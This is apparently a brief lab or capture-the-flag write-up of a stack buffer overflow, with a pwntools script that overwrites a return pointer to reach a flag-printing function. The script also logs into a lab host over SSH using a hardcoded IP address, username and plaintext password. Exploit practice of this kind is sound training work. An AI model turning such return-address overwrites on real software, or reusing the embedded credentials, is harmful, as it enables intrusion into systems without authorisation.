## Description
The program simply reads input from fgets, and already contains a function which prints the flag, so we can do a simple return pointer overwrite so the start function will return to the <jump_to_here> function located at `0x080492ab`
## Exploit

```python

from pwn import *

context.update(arch='i386', os='linux')

payload  = cyclic(cyclic_find(0x616f6161))
payload += p32(0xdeadbeef)
payload += p32(0x080492ab) 
payload += b'\x90'*20 # not needed 

s = ssh(user='lab03', host='54.156.238.139', password='c3235984')
p = s.process('/home/lab03/simple-bof/target', cwd='/home/lab03/simple-bof')
p.sendline(payload)
p.interactive()
```
